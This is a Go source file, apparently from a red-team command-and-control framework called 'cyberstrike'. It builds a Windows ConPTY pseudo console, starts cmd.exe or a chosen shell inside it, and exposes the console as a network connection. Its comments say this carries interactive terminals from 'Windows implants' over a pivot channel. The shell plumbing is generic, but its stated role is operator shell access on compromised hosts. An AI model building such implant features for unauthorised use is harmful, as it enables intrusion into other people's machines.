//go:build windows && !ghost

package main

import (
	"errors"
	"fmt"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"syscall"
	"time"
	"unsafe"

	"golang.org/x/sys/windows"

	pb "github.com/cyberstrike/cyberstrike/gen/go/cyberstrike/v1"
)

type ptyMeta struct {
	PID   uint32
	Shell string
}

type winPTYAddr struct{ name string }

func (a winPTYAddr) Network() string { return "pty" }
func (a winPTYAddr) String() string  { return a.name }

// winPTYConn adapts a Windows ConPTY pseudo console to net.Conn so the same
// L3 pivot credit-window loop used by Linux PTYs carries the interactive
// terminal stream without a second multiplexing implementation.
type winPTYConn struct {
	in        windows.Handle // client write end of ConPTY input pipe
	out       windows.Handle // client read end of ConPTY output pipe
	hpc       windows.Handle
	proc      windows.Handle
	pid       uint32
	closeOnce sync.Once
}

func (p *winPTYConn) Read(b []byte) (int, error) {
	if len(b) == 0 {
		return 0, nil
	}
	var n uint32
	if err := windows.ReadFile(p.out, b, &n, nil); err != nil {
		return int(n), err
	}
	return int(n), nil
}

func (p *winPTYConn) Write(b []byte) (int, error) {
	if len(b) == 0 {
		return 0, nil
	}
	var n uint32
	if err := windows.WriteFile(p.in, b, &n, nil); err != nil {
		return int(n), err
	}
	return int(n), nil
}

func (p *winPTYConn) Close() error {
	p.closeOnce.Do(func() {
		// ClosePseudoConsole terminates the attached process tree and closes
		// the pseudoconsole side of the pipes, unblocking our reader.
		if p.hpc != 0 {
			windows.ClosePseudoConsole(p.hpc)
			p.hpc = 0
		}
		if p.proc != 0 {
			_ = windows.TerminateProcess(p.proc, 1)
			_, _ = windows.WaitForSingleObject(p.proc, 500)
			_ = windows.CloseHandle(p.proc)
			p.proc = 0
		}
		if p.in != 0 {
			_ = windows.CancelIoEx(p.in, nil)
			_ = windows.CloseHandle(p.in)
			p.in = 0
		}
		if p.out != 0 {
			_ = windows.CancelIoEx(p.out, nil)
			_ = windows.CloseHandle(p.out)
			p.out = 0
		}
	})
	return nil
}

func (p *winPTYConn) LocalAddr() net.Addr             { return winPTYAddr{"pty-local"} }
func (p *winPTYConn) RemoteAddr() net.Addr            { return winPTYAddr{"pty-remote"} }
func (p *winPTYConn) SetDeadline(time.Time) error     { return nil }
func (p *winPTYConn) SetReadDeadline(time.Time) error { return nil }
func (p *winPTYConn) SetWriteDeadline(time.Time) error {
	return nil
}

func (p *winPTYConn) Resize(cols, rows uint32) error {
	if cols == 0 || rows == 0 || cols > 500 || rows > 200 {
		return errors.New("pty: invalid window size")
	}
	if p.hpc == 0 {
		return errors.New("pty: console is closed")
	}
	if err := windows.ResizePseudoConsole(p.hpc, windows.Coord{X: int16(cols), Y: int16(rows)}); err != nil {
		return fmt.Errorf("pty: resize conpty: %w", err)
	}
	return nil
}

func isPTYConn(conn net.Conn) bool {
	_, ok := conn.(*winPTYConn)
	return ok
}

func resolveWindowsPTYShell(raw string) (string, error) {
	shell := strings.TrimSpace(raw)
	// Treat POSIX shell defaults (sent by clients/UI that assume Linux) as
	// "use the Windows default shell" on Windows implants.
	if shell == "" || shell == "/bin/sh" || shell == "/bin/bash" {
		shell = strings.TrimSpace(os.Getenv("ComSpec"))
		if shell == "" {
			shell = "cmd.exe"
		}
	}
	if len(shell) > 256 || strings.ContainsAny(shell, "\x00\r\n") {
		return "", errors.New("pty: invalid shell path")
	}
	resolved, err := exec.LookPath(shell)
	if err != nil {
		return "", fmt.Errorf("pty: shell %q not found", shell)
	}
	info, err := os.Stat(resolved)
	if err != nil {
		return "", fmt.Errorf("pty: shell %q: %w", resolved, err)
	}
	if info.IsDir() {
		return "", fmt.Errorf("pty: shell %q is a directory", resolved)
	}
	if abs, absErr := filepath.Abs(resolved); absErr == nil {
		return abs, nil
	}
	return resolved, nil
}

var (
	kernel32DLL        = syscall.NewLazyDLL("kernel32.dll")
	procCreateProcessW = kernel32DLL.NewProc("CreateProcessW")
)

// openPTYConn creates a Windows pseudo console (ConPTY, Windows 10 1809+),
// starts the requested shell attached to it via PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE,
// and returns the console master as net.Conn.
func openPTYConn(open *pb.PivotOpen) (net.Conn, ptyMeta, error) {
	shell, err := resolveWindowsPTYShell(open.GetShell())
	if err != nil {
		return nil, ptyMeta{}, err
	}
	cols, rows := open.GetCols(), open.GetRows()
	if cols == 0 {
		cols = 100
	}
	if rows == 0 {
		rows = 30
	}
	if cols > 500 {
		cols = 500
	}
	if rows > 200 {
		rows = 200
	}

	var inRead, inWrite windows.Handle
	if err := windows.CreatePipe(&inRead, &inWrite, nil, 0); err != nil {
		return nil, ptyMeta{}, fmt.Errorf("pty: create input pipe: %w", err)
	}
	var outRead, outWrite windows.Handle
	if err := windows.CreatePipe(&outRead, &outWrite, nil, 0); err != nil {
		_ = windows.CloseHandle(inRead)
		_ = windows.CloseHandle(inWrite)
		return nil, ptyMeta{}, fmt.Errorf("pty: create output pipe: %w", err)
	}
	cleanupPipes := func() {
		_ = windows.CloseHandle(inRead)
		_ = windows.CloseHandle(inWrite)
		_ = windows.CloseHandle(outRead)
		_ = windows.CloseHandle(outWrite)
	}

	var hpc windows.Handle
	if err := windows.CreatePseudoConsole(windows.Coord{X: int16(cols), Y: int16(rows)}, inRead, outWrite, 0, &hpc); err != nil {
		cleanupPipes()
		return nil, ptyMeta{}, fmt.Errorf("pty: create pseudo console: %w", err)
	}

	attrList, err := windows.NewProcThreadAttributeList(1)
	if err != nil {
		windows.ClosePseudoConsole(hpc)
		_ = windows.CloseHandle(inWrite)
		_ = windows.CloseHandle(outRead)
		return nil, ptyMeta{}, fmt.Errorf("pty: attribute list: %w", err)
	}
	defer attrList.Delete()
	// PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE takes the HPCON handle value itself
	// (not the address of the variable). Reinterpret through a pointer cast
	// instead of a direct uintptr->unsafe.Pointer conversion so go vet's
	// unsafeptr analyzer stays clean while preserving the exact handle bits.
	hpcValue := *(*unsafe.Pointer)(unsafe.Pointer(&hpc))
	if err := attrList.Update(windows.PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE, hpcValue, unsafe.Sizeof(hpc)); err != nil {
		windows.ClosePseudoConsole(hpc)
		_ = windows.CloseHandle(inWrite)
		_ = windows.CloseHandle(outRead)
		return nil, ptyMeta{}, fmt.Errorf("pty: set pseudo console attribute: %w", err)
	}

	shellPtr, err := windows.UTF16PtrFromString(shell)
	if err != nil {
		windows.ClosePseudoConsole(hpc)
		_ = windows.CloseHandle(inWrite)
		_ = windows.CloseHandle(outRead)
		return nil, ptyMeta{}, fmt.Errorf("pty: encode shell path: %w", err)
	}
	cmdLine, err := windows.UTF16PtrFromString(`"` + shell + `"`)
	if err != nil {
		windows.ClosePseudoConsole(hpc)
		_ = windows.CloseHandle(inWrite)
		_ = windows.CloseHandle(outRead)
		return nil, ptyMeta{}, fmt.Errorf("pty: encode command line: %w", err)
	}
	var si windows.StartupInfoEx
	si.Cb = uint32(unsafe.Sizeof(si))
	si.Flags = windows.STARTF_USESTDHANDLES
	// Explicitly clear inherited standard handles: when the Workhorse process
	// itself was launched with redirected stdio, CreateProcessW would otherwise
	// hand those parent handles to the child instead of the ConPTY channels.
	si.StdInput, si.StdOutput, si.StdErr = 0, 0, 0
	si.ProcThreadAttributeList = attrList.List()
	var pi windows.ProcessInformation
	r1, _, callErr := procCreateProcessW.Call(
		uintptr(unsafe.Pointer(shellPtr)),
		uintptr(unsafe.Pointer(cmdLine)),
		0, // process security
		0, // thread security
		0, // inherit handles: ConPTY attribute carries the stdio handles
		windows.EXTENDED_STARTUPINFO_PRESENT,
		0, // inherit environment
		0, // current directory
		uintptr(unsafe.Pointer(&si)),
		uintptr(unsafe.Pointer(&pi)),
	)
	runtime.KeepAlive(hpc)
	runtime.KeepAlive(shellPtr)
	runtime.KeepAlive(cmdLine)
	runtime.KeepAlive(&si)
	if r1 == 0 {
		windows.ClosePseudoConsole(hpc)
		_ = windows.CloseHandle(inRead)
		_ = windows.CloseHandle(outWrite)
		_ = windows.CloseHandle(inWrite)
		_ = windows.CloseHandle(outRead)
		if callErr != nil && callErr != syscall.Errno(0) {
			return nil, ptyMeta{}, fmt.Errorf("pty: CreateProcessW %s: %w", shell, callErr)
		}
		return nil, ptyMeta{}, fmt.Errorf("pty: CreateProcessW %s failed", shell)
	}
	_ = windows.CloseHandle(pi.Thread)
	// The pseudoconsole owns duplicates of the input-read/output-write ends
	// once the child is created; close our copies after CreateProcess returns.
	_ = windows.CloseHandle(inRead)
	_ = windows.CloseHandle(outWrite)
	conn := &winPTYConn{
		in:   inWrite,
		out:  outRead,
		hpc:  hpc,
		proc: pi.Process,
		pid:  pi.ProcessId,
	}
	return conn, ptyMeta{PID: pi.ProcessId, Shell: shell}, nil
}
